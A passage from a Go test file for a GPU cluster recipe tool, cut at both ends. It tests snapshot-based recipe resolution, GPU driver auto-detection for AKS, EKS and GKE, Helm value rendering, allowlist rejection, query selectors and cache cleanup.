	result, err := client.ResolveRecipeFromCriteriaWithProfile(
		t.Context(), aicr.WrapCriteria(criteria), "gpuStack=operator-managed",
	)
	if err != nil {
		t.Fatalf("ResolveRecipeFromCriteriaWithProfile: %v", err)
	}
	if result.SelectedProfile == nil ||
		result.SelectedProfile.Value != "operator-managed" ||
		result.Resolved().APIVersion != recipe.RecipeProfileAPIVersion {

		t.Fatalf("profile result = %#v, apiVersion=%q",
			result.SelectedProfile, result.Resolved().APIVersion)
	}
	values, err := result.Resolved().GetValuesForComponentWithContext(t.Context(), "gpu-operator")
	if err != nil {
		t.Fatalf("GetValuesForComponentWithContext: %v", err)
	}
	if enabled := values["driver"].(map[string]any)["enabled"]; enabled != true {
		t.Fatalf("driver.enabled = %v, want true", enabled)
	}

	entries, err := client.ListCatalog(t.Context(), &aicr.Criteria{Service: "eks"})
	if err != nil {
		t.Fatalf("ListCatalog: %v", err)
	}
	for _, entry := range entries {
		if entry.Name == "profile-eks" {
			if entry.Profile == nil || entry.Profile.Default != "driver-installed" {
				t.Fatalf("catalog profile = %#v", entry.Profile)
			}
			return
		}
	}
	t.Fatal("profile-eks catalog entry not found")
}

// TestResolveRecipeFromSnapshot proves the snapshot-evaluator resolve path:
// ResolveRecipeFromSnapshot builds a recipe from explicit Criteria while
// evaluating its resolution constraints against an observed cluster Snapshot
// (mirroring `aicr recipe --snapshot`). A snapshot reporting K8s server
// version v1.34.0 satisfies the strictest readiness constraint on the
// h100-eks-training chain (">= 1.33"), so the OS-pinned/version-gated
// overlays are NOT excluded and the resolved recipe carries ComponentRefs —
// proving the constraint evaluator ran without error against the snapshot.
func TestResolveRecipeFromSnapshot(t *testing.T) {
	t.Parallel()

	c, err := aicr.NewClient(aicr.WithRecipeSource(aicr.EmbeddedSource()), aicr.WithVersion("v1.2.3"))
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	defer c.Close()

	crit, err := recipe.BuildCriteriaWithRegistry(nil,
		recipe.WithServiceRegistry("eks"),
		recipe.WithAcceleratorRegistry("h100"),
		recipe.WithIntentRegistry("training"),
	)
	if err != nil {
		t.Fatalf("BuildCriteria: %v", err)
	}

	// k8sVersionSnapshot() reports v1.34.0, which clears the
	// h100-eks-training chain's strictest readiness constraint (">= 1.33").
	snap := k8sVersionSnapshot()

	rec, err := c.ResolveRecipeFromSnapshot(t.Context(), aicr.WrapCriteria(crit), snap)
	if err != nil {
		t.Fatalf("ResolveRecipeFromSnapshot: %v", err)
	}
	if rec == nil {
		t.Fatal("expected non-nil *RecipeResult")
	}
	resolved := rec.Resolved()
	if resolved == nil {
		t.Fatal("expected non-nil Resolved()")
	}
	if len(resolved.ComponentRefs) == 0 {
		t.Fatal("expected component refs (snapshot satisfies the chain's constraints, so overlays must not be excluded)")
	}
	// Version is threaded through the builder just as on the criteria path.
	if resolved.Metadata.Version != "v1.2.3" {
		t.Fatalf("version not threaded: %q", resolved.Metadata.Version)
	}
}

// gpuOperatorDriverEnabled pulls the injected driver.enabled bool from
// a resolved recipe's gpu-operator ComponentRef Overrides map. Returns
// (value, true) when the override key is present with a bool value;
// (false, false) when the key is absent — which is the "no injection"
// signal the snapshot-driven auto-detect tests assert on.
func gpuOperatorDriverEnabled(t *testing.T, rec *aicr.RecipeResult) (bool, bool) {
	t.Helper()
	if rec == nil {
		t.Fatal("nil RecipeResult")
	}
	resolved := rec.Resolved()
	if resolved == nil {
		t.Fatal("nil Resolved()")
	}
	for _, ref := range resolved.ComponentRefs {
		if ref.Name != "gpu-operator" {
			continue
		}
		driver, ok := ref.Overrides["driver"].(map[string]any)
		if !ok {
			return false, false
		}
		v, ok := driver["enabled"].(bool)
		return v, ok
	}
	t.Fatal("gpu-operator ref not found in resolved recipe")
	return false, false
}

// TestResolveRecipeFromSnapshot_GPUDriverAutoDetect table-drives every
// snapshot->resolve scenario the auto-detect must handle. Consolidates
// the earlier per-provider tests so a new case (e.g. an intent variant,
// a future preinstalled-profile overlay) is a single row rather than a
// new test function.
//
// Post-M1 behavior matrix:
//   - AKS + Preinstalled -> INJECTED. This test asserts only the
//     driver.enabled=false injection. The rest of the coordinated AKS
//     azure-managed profile (toolkit.enabled=false, operator.runtimeClass=
//     nvidia-container-runtime, gdrcopy.enabled=false) is pinned by
//     TestAKSDriverOnlyProfileTuple in pkg/recipe, and the DRA driver-root
//     half by TestDriverRootLockstep — the override is semantically
//     idempotent and safe because those values already declare the profile.
//   - EKS + Preinstalled -> SKIPPED. The bare EKS overlay carries no
//     preinstalled-driver marker (base values.yaml has
//     driver.enabled=true), so the gate refuses to land a lone
//     driver.enabled=false and logs a warning instead. The bug fix
//     waits on a full EKS preinstalled-driver overlay.
//   - GKE-COS + Preinstalled -> INJECTED. The GKE-COS values file
//     already declares driver.enabled=false plus the coordinated
//     toolkit / driverInstallDir settings, so the override is
//     semantically idempotent and safe.
//   - Preinstalled-profile overlay (AKS, GKE-COS) + Absent -> no
//     override, but metadata.gpuDriverState=absent is recorded and a
//     warning logged. The recipe assumes a platform-provided driver the
//     cluster does not have (e.g. an AKS pool created with
//     --gpu-driver none); the recorded state makes the bundle-time
//     CheckDriverOwnershipCoherence validation fail closed unless the
//     GPU-Operator-managed --set overrides are supplied (resolution
//     itself cannot fail: `aicr recipe` has no --set escape hatch).
//   - EKS (operator installs the driver) + Absent -> no override. State
//     recorded for auditability, bundle gate self-disarms because the
//     operator installs the driver.
//   - Any provider + Unknown (k8s-only snapshot) -> no override, no
//     recorded state.
func TestResolveRecipeFromSnapshot_GPUDriverAutoDetect(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name         string
		service      string
		os           string // "" leaves criteria OS unset
		profile      string // "" resolves the declaration default
		snap         *aicr.Snapshot
		wantInjected bool
		wantState    string // expected Metadata.GPUDriverState ("" = not recorded)
		// wantDriverEnabled, when set, asserts the exact final
		// driver.enabled value — used to prove injector subordination
		// where the profile fragment and the injector disagree.
		wantDriverEnabled *bool
		wantErr           string // non-empty: resolution must fail closed with this
	}{
		{
			name:         "aks + preinstalled snapshot injects (profile gate satisfied)",
			service:      "aks",
			snap:         gpuHardwareSnapshot(true),
			wantInjected: true,
			wantState:    recipe.GPUDriverStatePreinstalled,
		},
		{
			// Pre-profile behavior recorded GPUDriverStateAbsent and deferred
			// to the bundle-time gate. The gpuStack profile supersedes that:
			// a None-mode pool snapshot fails the default azure-managed value's
			// distinguishing constraint at resolution. Select
			// gpuStack=operator-managed for these pools instead.
			name:    "aks + absent snapshot fails the azure-managed constraint",
			service: "aks",
			snap:    gpuHardwareSnapshot(false),
			wantErr: `constraint "K8s.aks-gpu-pools.gpu-driver" failed`,
		},
		{
			// The pool reading and the sampled node can legitimately
			// disagree: Install-mode pools during a failed AKS driver
			// install or mid-reimage sample driver-loaded=false. The
			// azure-managed constraint (gpu-driver=Install) still passes —
			// pool mode is the ownership contract, not live state — and
			// the legacy post-processing records GPUDriverStateAbsent for
			// the bundle-time coherence gate. driver.enabled=false is
			// present from the profile fragment itself (wantInjected here
			// observes the final override, not its provenance).
			name:         "aks + Install pools with driver absent passes constraint, records absent",
			service:      "aks",
			snap:         gpuHardwareSnapshotPools("Install", false),
			wantInjected: true,
			wantState:    recipe.GPUDriverStateAbsent,
		},
		{
			// Subordination, pinned against the real embedded AKS
			// declaration at its sharp case: gpuStack=operator-managed sets
			// driver.enabled=true while the sampled node reports a loaded
			// driver — the legacy auto-override wants to inject false on
			// exactly that path. The profile owns it, so the injector
			// must skip and the fragment's true must survive; an injector
			// regression here would bake a divergence from the recipe's
			// own recorded profile that no bundle-time lock can catch.
			name:              "aks + operator profile + preinstalled driver: injector subordinated on owned path",
			service:           "aks",
			profile:           "gpuStack=operator-managed",
			snap:              gpuHardwareSnapshotPools("None", true),
			wantState:         recipe.GPUDriverStatePreinstalled,
			wantDriverEnabled: func() *bool { b := true; return &b }(),
		},
		{
			name:         "eks bare + preinstalled snapshot skips (no profile gate)",
			service:      "eks",
			snap:         gpuHardwareSnapshot(true),
			wantInjected: false,
			wantState:    recipe.GPUDriverStatePreinstalled,
		},
		{
			name:      "eks + absent snapshot leaves defaults alone (operator installs the driver)",
			service:   "eks",
			snap:      gpuHardwareSnapshot(false),
			wantState: recipe.GPUDriverStateAbsent,
		},
		{
			name:         "gke-cos + preinstalled snapshot injects (profile gate satisfied)",
			service:      "gke",
			os:           "cos",
			snap:         gpuHardwareSnapshot(true),
			wantInjected: true,
			wantState:    recipe.GPUDriverStatePreinstalled,
		},
		{
			name:      "gke-cos + absent snapshot records state for the bundle-time gate",
			service:   "gke",
			os:        "cos",
			snap:      gpuHardwareSnapshot(false),
			wantState: recipe.GPUDriverStateAbsent,
		},
		{
			// A snapshot without the pool projection cannot qualify either
			// value: DD3 fails closed on unavailable provider data.
			name:    "aks + k8s-only snapshot fails closed (no pool reading)",
			service: "aks",
			snap:    k8sVersionSnapshot(),
			wantErr: `reading "K8s.aks-gpu-pools.gpu-driver" is unavailable`,
		},
		{
			// Pre-profile behavior treated a topology-less snapshot as
			// Unknown and skipped the injector. The gpuStack profile
			// supersedes that: the operator default's node-set constraint
			// cannot be evaluated without NodeTopology label readings, and
			// an unavailable reading fails closed (ADR-015 DD1) with the
			// distinguishable diagnostic.
			name:    "gke-cos + k8s-only snapshot fails closed (no topology reading)",
			service: "gke",
			os:      "cos",
			snap:    k8sVersionSnapshot(),
			wantErr: `reading "NodeTopology.gpu-nodes.label" is unavailable`,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			c, err := aicr.NewClient(aicr.WithRecipeSource(aicr.EmbeddedSource()))
			if err != nil {
				t.Fatalf("NewClient: %v", err)
			}
			t.Cleanup(func() { _ = c.Close() })

			opts := []recipe.RegistryCriteriaOption{
				recipe.WithServiceRegistry(tt.service),
				recipe.WithAcceleratorRegistry("h100"),
				recipe.WithIntentRegistry("training"),
			}
			if tt.os != "" {
				opts = append(opts, recipe.WithOSRegistry(tt.os))
			}
			crit, err := recipe.BuildCriteriaWithRegistry(nil, opts...)
			if err != nil {
				t.Fatalf("BuildCriteria: %v", err)
			}

			rec, err := c.ResolveRecipeFromSnapshotWithProfile(t.Context(), aicr.WrapCriteria(crit), tt.snap, tt.profile)
			if tt.wantErr != "" {
				if err == nil || !strings.Contains(err.Error(), tt.wantErr) {
					t.Fatalf("ResolveRecipeFromSnapshot error = %v, want containing %q", err, tt.wantErr)
				}
				return
			}
			if err != nil {
				t.Fatalf("ResolveRecipeFromSnapshot: %v", err)
			}

			if got := rec.Resolved().Metadata.GPUDriverState; got != tt.wantState {
				t.Errorf("Metadata.GPUDriverState = %q, want %q", got, tt.wantState)
			}

			enabled, present := gpuOperatorDriverEnabled(t, rec)
			if tt.wantDriverEnabled != nil {
				if !present {
					t.Fatal("driver.enabled override missing")
				}
				if enabled != *tt.wantDriverEnabled {
					t.Fatalf("driver.enabled = %v, want %v (injector must not overwrite the profile-owned value)", enabled, *tt.wantDriverEnabled)
				}
				return
			}
			if tt.wantInjected {
				if !present {
					t.Fatal("driver.enabled override missing — expected the auto-detect injection")
				}
				if enabled {
					t.Fatalf("driver.enabled = true, want false")
				}
				return
			}
			if present {
				t.Fatalf("driver.enabled override present (value=%v), want no injection", enabled)
			}
		})
	}
}

// TestBundleComponents_GPUDriverAutoDetect_RendersInHelmValues closes the
// end-to-end loop: after ResolveRecipeFromSnapshot injects the override,
// prove it actually reaches the rendered Helm values a deployer installs.
// The snapshot-driven Overrides["driver"]["enabled"] must beat the base
// values.yaml default (driver.enabled=true at
// recipes/components/gpu-operator/values.yaml:153) in the final bundle
// output, per the base -> ValuesFile -> Overrides precedence merge in
// pkg/recipe/adapter.go. This closes the "config-propagation" gap the
// per-provider unit tests do not exercise on their own.
func TestBundleComponents_GPUDriverAutoDetect_RendersInHelmValues(t *testing.T) {
	t.Parallel()

	c, err := aicr.NewClient(aicr.WithRecipeSource(aicr.EmbeddedSource()))
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	defer c.Close()

	// GKE-COS is the current fixture whose valuesFile already declares
	// driver.enabled=false, so the auto-detect gate lets the injection
	// through and we can prove it beats the base values.yaml default in
	// the rendered Helm values. Bare EKS overlays are gated out
	// pending a full preinstalled-driver profile.
	crit, err := recipe.BuildCriteriaWithRegistry(nil,
		recipe.WithServiceRegistry("gke"),
		recipe.WithAcceleratorRegistry("h100"),
		recipe.WithOSRegistry("cos"),
		recipe.WithIntentRegistry("training"),
	)
	if err != nil {
		t.Fatalf("BuildCriteria: %v", err)
	}

	rec, err := c.ResolveRecipeFromSnapshot(t.Context(), aicr.WrapCriteria(crit), gpuHardwareSnapshot(true))
	if err != nil {
		t.Fatalf("ResolveRecipeFromSnapshot: %v", err)
	}

	bundles, err := c.BundleComponents(t.Context(), rec)
	if err != nil {
		t.Fatalf("BundleComponents: %v", err)
	}

	var found bool
	for _, b := range bundles {
		if b.Component.Name != "gpu-operator" {
			continue
		}
		found = true
		if len(b.HelmValues) == 0 {
			t.Fatal("gpu-operator HelmValues is empty")
		}
		var v map[string]any
		if err := yaml.Unmarshal(b.HelmValues, &v); err != nil {
			t.Fatalf("unmarshal HelmValues: %v", err)
		}
		driver, ok := v["driver"].(map[string]any)
		if !ok {
			t.Fatalf("rendered helm values have no driver map; got %v", v["driver"])
		}
		enabled, ok := driver["enabled"].(bool)
		if !ok {
			t.Fatalf("driver.enabled = %v (%T), want bool", driver["enabled"], driver["enabled"])
		}
		if enabled {
			t.Fatal("driver.enabled = true in rendered Helm values — snapshot-driven Overrides did not beat the base values.yaml default")
		}
	}
	if !found {
		t.Fatal("gpu-operator not found in BundleComponents output")
	}
}

// TestResolveRecipeFromSnapshot_NilArgs pins the bounds-checking contract:
// nil receiver, nil context, nil criteria, and nil snapshot each surface a
// structured ErrCodeInvalidRequest rather than panicking on a nil dereference.
func TestResolveRecipeFromSnapshot_NilArgs(t *testing.T) {
	t.Parallel()

	c, err := aicr.NewClient(aicr.WithRecipeSource(aicr.EmbeddedSource()))
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	t.Cleanup(func() { _ = c.Close() })

	crit, err := recipe.BuildCriteriaWithRegistry(nil,
		recipe.WithAcceleratorRegistry("h100"),
		recipe.WithIntentRegistry("training"),
	)
	if err != nil {
		t.Fatalf("BuildCriteria: %v", err)
	}
	snap := k8sVersionSnapshot()

	facadeCrit := aicr.WrapCriteria(crit)

	// Nil receiver: must not panic; returns an error.
	t.Run("nil receiver", func(t *testing.T) {
		t.Parallel()
		var nilClient *aicr.Client
		if _, err := nilClient.ResolveRecipeFromSnapshot(context.Background(), facadeCrit, snap); err == nil {
			t.Fatal("expected error from nil receiver, got nil")
		}
	})

	// The remaining guards return a structured ErrCodeInvalidRequest.
	tests := []struct {
		name string
		ctx  context.Context
		crit *aicr.Criteria
		snap *aicr.Snapshot
	}{
		{name: "nil context", ctx: nil, crit: facadeCrit, snap: snap},
		{name: "nil criteria", ctx: context.Background(), crit: nil, snap: snap},
		{name: "nil snapshot", ctx: context.Background(), crit: facadeCrit, snap: nil},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			_, err := c.ResolveRecipeFromSnapshot(tt.ctx, tt.crit, tt.snap)
			if err == nil {
				t.Fatalf("expected error for %s, got nil", tt.name)
			}
			var se *aicrerrors.StructuredError
			if !errors.As(err, &se) {
				t.Fatalf("expected *aicrerrors.StructuredError, got %T: %v", err, err)
			}
			if se.Code != aicrerrors.ErrCodeInvalidRequest {
				t.Errorf("expected ErrCodeInvalidRequest, got %s", se.Code)
			}
		})
	}
}

// TestResolveRecipeFromSnapshotRejectsOutOfAllowList proves allowlist
// enforcement applies on the snapshot path too: a Client allowing only h100
// rejects a b200 request before any recipe is built — even though a snapshot
// is supplied.
func TestResolveRecipeFromSnapshotRejectsOutOfAllowList(t *testing.T) {
	t.Parallel()

	al := &aicr.AllowLists{
		Accelerators: []string{string(recipe.CriteriaAcceleratorH100)},
	}
	c, err := aicr.NewClient(
		aicr.WithRecipeSource(aicr.EmbeddedSource()),
		aicr.WithAllowLists(al),
	)
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	t.Cleanup(func() { _ = c.Close() })

	crit, err := recipe.BuildCriteriaWithRegistry(nil,
		recipe.WithAcceleratorRegistry("b200"),
		recipe.WithIntentRegistry("training"),
	)
	if err != nil {
		t.Fatalf("BuildCriteria: %v", err)
	}

	_, err = c.ResolveRecipeFromSnapshot(t.Context(), aicr.WrapCriteria(crit), k8sVersionSnapshot())
	if err == nil {
		t.Fatal("expected allowlist rejection for b200, got nil error")
	}
	var se *aicrerrors.StructuredError
	if !errors.As(err, &se) {
		t.Fatalf("expected *aicrerrors.StructuredError, got %T: %v", err, err)
	}
	if se.Code != aicrerrors.ErrCodeInvalidRequest {
		t.Errorf("expected ErrCodeInvalidRequest, got %s", se.Code)
	}
}

// TestResolveRecipeFromCriteriaRejectsOutOfAllowList proves that a Client
// configured with an allowlist rejects a ResolveRecipeFromCriteria call
// whose accelerator is outside the allowed set. The allowlist permits only
// h100; requesting b200 must surface a structured error before any recipe
// is built.
func TestResolveRecipeFromCriteriaRejectsOutOfAllowList(t *testing.T) {
	t.Parallel()

	al := &aicr.AllowLists{
		Accelerators: []string{string(recipe.CriteriaAcceleratorH100)},
	}
	c, err := aicr.NewClient(
		aicr.WithRecipeSource(aicr.EmbeddedSource()),
		aicr.WithAllowLists(al),
	)
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	t.Cleanup(func() { _ = c.Close() })

	crit, err := recipe.BuildCriteriaWithRegistry(nil,
		recipe.WithAcceleratorRegistry("b200"),
		recipe.WithIntentRegistry("training"),
	)
	if err != nil {
		t.Fatalf("BuildCriteria: %v", err)
	}

	_, err = c.ResolveRecipeFromCriteria(t.Context(), aicr.WrapCriteria(crit))
	if err == nil {
		t.Fatal("expected allowlist rejection for b200, got nil error")
	}
	var se *aicrerrors.StructuredError
	if !errors.As(err, &se) {
		t.Fatalf("expected *aicrerrors.StructuredError, got %T: %v", err, err)
	}
	if se.Code != aicrerrors.ErrCodeInvalidRequest {
		t.Errorf("expected ErrCodeInvalidRequest, got %s", se.Code)
	}
}

// TestSelectFromRecipe proves the hydrate+select helper mirrors
// `aicr query`: a dot-path selector extracts a nested value from a
// resolved recipe, and an empty selector returns the whole hydrated
// structure. The recipe is resolved from embedded data so the test is
// hermetic.
func TestSelectFromRecipe(t *testing.T) {
	t.Parallel()

	c, err := aicr.NewClient(aicr.WithRecipeSource(aicr.EmbeddedSource()))
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	defer c.Close()

	crit, err := recipe.BuildCriteriaWithRegistry(nil,
		recipe.WithServiceRegistry("eks"),
		recipe.WithAcceleratorRegistry("h100"),
		recipe.WithIntentRegistry("training"),
	)
	if err != nil {
		t.Fatalf("BuildCriteria: %v", err)
	}
	rec, err := c.ResolveRecipeFromCriteria(t.Context(), aicr.WrapCriteria(crit))
	if err != nil {
		t.Fatalf("ResolveRecipeFromCriteria: %v", err)
	}

	// Dot-path selector into a known embedded value.
	got, err := aicr.SelectFromRecipe(rec, "components.gpu-operator.values.driver.version")
	if err != nil {
		t.Fatalf("SelectFromRecipe(driver.version): %v", err)
	}
	if got == nil {
		t.Fatal("expected non-nil value for components.gpu-operator.values.driver.version")
	}

	// Empty selector returns the entire hydrated structure.
	all, err := aicr.SelectFromRecipe(rec, "")
	if err != nil {
		t.Fatalf("SelectFromRecipe(empty): %v", err)
	}
	if all == nil {
		t.Fatal("expected non-nil hydrated structure for empty selector")
	}

	// nil recipe is rejected.
	if _, err := aicr.SelectFromRecipe(nil, ""); err == nil {
		t.Fatal("expected error for nil recipe, got nil")
	}
}

// TestSelectFromRecipeWithContextCancellation proves the context-aware
// selector honors caller cancellation: hydration reads each component's
// values through the DataProvider, so an already-canceled context must abort
// the hydration rather than run it to completion under a self-created
// context.Background (the defect #2020 tracked).
//
// The failure is classified as a hydration failure, not a selector-path
// failure: the outermost code is never ErrCodeNotFound, which is what lets
// the REST handler map hydrate to 5xx and selector to 404 without a parallel
// hydrate+select implementation.
func TestSelectFromRecipeWithContextCancellation(t *testing.T) {
	t.Parallel()

	c, err := aicr.NewClient(aicr.WithRecipeSource(aicr.EmbeddedSource()))
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	defer c.Close()

	crit, err := recipe.BuildCriteriaWithRegistry(nil,
		recipe.WithServiceRegistry("eks"),
		recipe.WithAcceleratorRegistry("h100"),
		recipe.WithIntentRegistry("training"),
	)
	if err != nil {
		t.Fatalf("BuildCriteria: %v", err)
	}
	rec, err := c.ResolveRecipeFromCriteria(t.Context(), aicr.WrapCriteria(crit))
	if err != nil {
		t.Fatalf("ResolveRecipeFromCriteria: %v", err)
	}

	// Sanity: the selector resolves under a live context, so a failure below
	// is attributable to cancellation rather than a bad selector.
	if _, liveErr := aicr.SelectFromRecipeWithContext(t.Context(), rec,
		"components.gpu-operator.values.driver.version"); liveErr != nil {
		t.Fatalf("SelectFromRecipeWithContext(live ctx): %v", liveErr)
	}

	canceled, cancel := context.WithCancel(t.Context())
	cancel()

	_, err = aicr.SelectFromRecipeWithContext(canceled, rec,
		"components.gpu-operator.values.driver.version")
	if err == nil {
		t.Fatal("SelectFromRecipeWithContext(canceled ctx) = nil error, want hydration abort")
	}

	var se *aicrerrors.StructuredError
	if !errors.As(err, &se) {
		t.Fatalf("SelectFromRecipeWithContext(canceled ctx) error = %v, want *StructuredError", err)
	}
	if se.Code == aicrerrors.ErrCodeNotFound {
		t.Fatalf("hydration failure surfaced outermost code %s; the facade contract reserves "+
			"ErrCodeNotFound for selector-path failures so callers can map it to 404", se.Code)
	}
	if !errors.Is(err, context.Canceled) {
		t.Errorf("SelectFromRecipeWithContext(canceled ctx) error = %v, want context.Canceled in chain", err)
	}
}

// TestSelectFromRecipeNotFoundIsOutermostCode pins the error contract the
// REST query handler maps on: a missing selector path surfaces
// ErrCodeNotFound as the OUTERMOST structured code.
func TestSelectFromRecipeNotFoundIsOutermostCode(t *testing.T) {
	t.Parallel()

	c, err := aicr.NewClient(aicr.WithRecipeSource(aicr.EmbeddedSource()))
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	defer c.Close()

	crit, err := recipe.BuildCriteriaWithRegistry(nil,
		recipe.WithServiceRegistry("eks"),
		recipe.WithAcceleratorRegistry("h100"),
		recipe.WithIntentRegistry("training"),
	)
	if err != nil {
		t.Fatalf("BuildCriteria: %v", err)
	}
	rec, err := c.ResolveRecipeFromCriteria(t.Context(), aicr.WrapCriteria(crit))
	if err != nil {
		t.Fatalf("ResolveRecipeFromCriteria: %v", err)
	}

	_, err = aicr.SelectFromRecipeWithContext(t.Context(), rec, "components.no-such-component")
	if err == nil {
		t.Fatal("SelectFromRecipeWithContext(missing path) = nil error, want ErrCodeNotFound")
	}
	var se *aicrerrors.StructuredError
	if !errors.As(err, &se) {
		t.Fatalf("error = %v, want *StructuredError", err)
	}
	if se.Code != aicrerrors.ErrCodeNotFound {
		t.Errorf("outermost code = %s, want %s", se.Code, aicrerrors.ErrCodeNotFound)
	}
}

// TestWrapResolvedIsQueryable proves the projection path the REST query
// handler depends on: a pkg/recipe.RecipeResult obtained from Resolved()
// (and possibly re-projected by the caller) round-trips back into a
// queryable facade RecipeResult without an owning Client.
func TestWrapResolvedIsQueryable(t *testing.T) {
	t.Parallel()

	c, err := aicr.NewClient(aicr.WithRecipeSource(aicr.EmbeddedSource()))
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	defer c.Close()

	crit, err := recipe.BuildCriteriaWithRegistry(nil,
		recipe.WithServiceRegistry("eks"),
		recipe.WithAcceleratorRegistry("h100"),
		recipe.WithIntentRegistry("training"),
	)
	if err != nil {
		t.Fatalf("BuildCriteria: %v", err)
	}
	rec, err := c.ResolveRecipeFromCriteria(t.Context(), aicr.WrapCriteria(crit))
	if err != nil {
		t.Fatalf("ResolveRecipeFromCriteria: %v", err)
	}

	if aicr.WrapResolved(nil) != nil {
		t.Error("WrapResolved(nil) = non-nil, want nil")
	}

	selector := "components.gpu-operator.values.driver.version"
	want, err := aicr.SelectFromRecipeWithContext(t.Context(), rec, selector)
	if err != nil {
		t.Fatalf("SelectFromRecipeWithContext(resolved): %v", err)
	}

	wrapped := aicr.WrapResolved(rec.Resolved())
	got, err := aicr.SelectFromRecipeWithContext(t.Context(), wrapped, selector)
	if err != nil {
		t.Fatalf("SelectFromRecipeWithContext(WrapResolved): %v", err)
	}
	if !reflect.DeepEqual(got, want) {
		t.Errorf("WrapResolved selector = %v, want %v", got, want)
	}

	// Queryable only: the wrapped result carries no owning Client, so the
	// bundle path rejects it rather than silently bundling an unowned recipe.
	if _, err := c.BundleComponents(t.Context(), wrapped); err == nil {
		t.Error("BundleComponents(WrapResolved) = nil error, want ownership rejection")
	}
}

// TestSummarizeRecipe pins the facade summary to pkg/recipe.BuildSummary, and
// its rejection of a result that carries no internal recipe state.
func TestSummarizeRecipe(t *testing.T) {
	t.Parallel()

	resolved := &recipe.RecipeResult{
		APIVersion:      "aicr.run/v1",
		Kind:            recipe.RecipeResultKind,
		Criteria:        &recipe.Criteria{Service: recipe.CriteriaServiceEKS},
		ComponentRefs:   []recipe.ComponentRef{{Name: "gpu-operator", Type: recipe.ComponentTypeHelm, Version: "v1.0.0"}},
		DeploymentOrder: []string{"gpu-operator"},
	}
	want, err := recipe.BuildSummary(resolved)
	if err != nil {
		t.Fatalf("BuildSummary: %v", err)
	}

	tests := []struct {
		name    string
		result  *aicr.RecipeResult
		want    *aicr.RecipeSummary
		wantErr bool
	}{
		{name: "wrapped recipe", result: aicr.WrapResolved(resolved), want: want},
		{name: "nil result", wantErr: true},
		{name: "no internal state", result: &aicr.RecipeResult{}, wantErr: true},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			got, err := aicr.SummarizeRecipe(tt.result)
			if tt.wantErr {
				errorstest.WantReportedCode(t, err, aicrerrors.ErrCodeInvalidRequest)
				return
			}
			if err != nil {
				t.Fatalf("SummarizeRecipe: %v", err)
			}
			if len(got.Components) != 1 || !reflect.DeepEqual(got, tt.want) {
				t.Errorf("SummarizeRecipe = %+v, want %+v", got, tt.want)
			}
		})
	}
}

// componentNames extracts a slice of component names from a
// RecipeResult, suitable for error-message diagnostics. Keeps the
// assertion logic above readable.
func componentNames(r *aicr.RecipeResult) []string {
	if r == nil {
		return nil
	}
	out := make([]string, 0, len(r.Components))
	for _, c := range r.Components {
		out = append(out, c.Name)
	}
	return out
}

// TestClient_NoCacheGrowthAcrossManyCloseCycles is the acceptance-
// criterion test for the issue's "memory does not grow when N
// clients are created and released in a loop" requirement.
//
// Each NewClient call constructs a fresh LayeredDataProvider (unique
// pointer identity), so the recipe package's sync.Map caches —
// storeCache and registryCache, keyed by DataProvider — would
// accumulate N entries if Close didn't evict them. The test takes
// a baseline of both cache counts immediately before the loop and
// asserts they return to the same value after N iterations. Baseline
// math insulates the test from any parallel sibling's cache entries
// (those exist both before and after, so they cancel out in the diff).
//
// N is intentionally large (50) so a regression that leaks a single
// entry per Close cycle would push the delta well past any noise
// floor; running with -race confirms there's no concurrent map
// corruption while Close is racing the package-global cache writers.
//
// NOT t.Parallel: the recipe-package caches (storeCache, registryCache)
// are process-global sync.Maps. A parallel sibling test that constructs
// a Client populates those caches while this test runs, so the
// baseline-diff arithmetic would catch sibling entries as "growth"
// from this test's perspective. Running sequentially (during go test's
// pre-parallel phase) gives a clean baseline at minimal time cost.
func TestClient_NoCacheGrowthAcrossManyCloseCycles(t *testing.T) {
	const N = 50

	tmp := providertest.WriteDir(t, map[string][]byte{"registry.yaml": []byte(providertest.EmptyRegistryYAML)})

	baselineStore := recipe.CachedStoreCountForTesting()
	baselineRegistry := recipe.CachedRegistryCountForTesting()

	for i := range N {
		c, err := aicr.NewClient(aicr.WithRecipeSource(aicr.FilesystemSource(tmp)))
		if err != nil {
			t.Fatalf("iteration %d: NewClient: %v", i, err)
		}

		// ResolveRecipe forces both caches to populate for this
		// Client's DataProvider. Without this, only registryCache
		// would gain an entry (from buildDataProvider's construction
		// path); storeCache wouldn't, and the test would miss the
		// store-side leak.
		if _, err := c.ResolveRecipe(t.Context(), aicr.RecipeRequest{
			Service:     "eks",
			Accelerator: "h100",
			Intent:      "training",
		}); err != nil {
			t.Fatalf("iteration %d: ResolveRecipe: %v", i, err)
		}

		if err := c.Close(); err != nil {
			t.Fatalf("iteration %d: Close: %v", i, err)
		}
	}

	afterStore := recipe.CachedStoreCountForTesting()
	afterRegistry := recipe.CachedRegistryCountForTesting()

	if delta := afterStore - baselineStore; delta != 0 {
		t.Errorf("storeCache grew by %d after %d NewClient/Resolve/Close cycles; expected 0 (Close should evict)",
			delta, N)
	}
	if delta := afterRegistry - baselineRegistry; delta != 0 {
		t.Errorf("registryCache grew by %d after %d NewClient/Resolve/Close cycles; expected 0 (Close should evict)",
			delta, N)
	}
}

// A construction that fails after loading its catalog releases what Close
// would: the store and registry cached for its provider. Not t.Parallel, for
// the reason on TestClient_NoCacheGrowthAcrossManyCloseCycles.
func TestClient_NoCacheGrowthAcrossFailedConstructions(t *testing.T) {
	tmp := providertest.WriteDir(t, map[string][]byte{"registry.yaml": []byte(providertest.EmptyRegistryYAML)})
	t.Setenv(recipe.EnvAllowedServices, "not-a-service")

	baselineStore := recipe.CachedStoreCountForTesting()
	baselineRegistry := recipe.CachedRegistryCountForTesting()
	for i := range 3 {
		c, err := aicr.NewClientContext(t.Context(),
			aicr.WithRecipeSource(aicr.FilesystemSource(tmp)), aicr.WithAllowListsFromEnv())
		if err == nil {
			_ = c.Close()
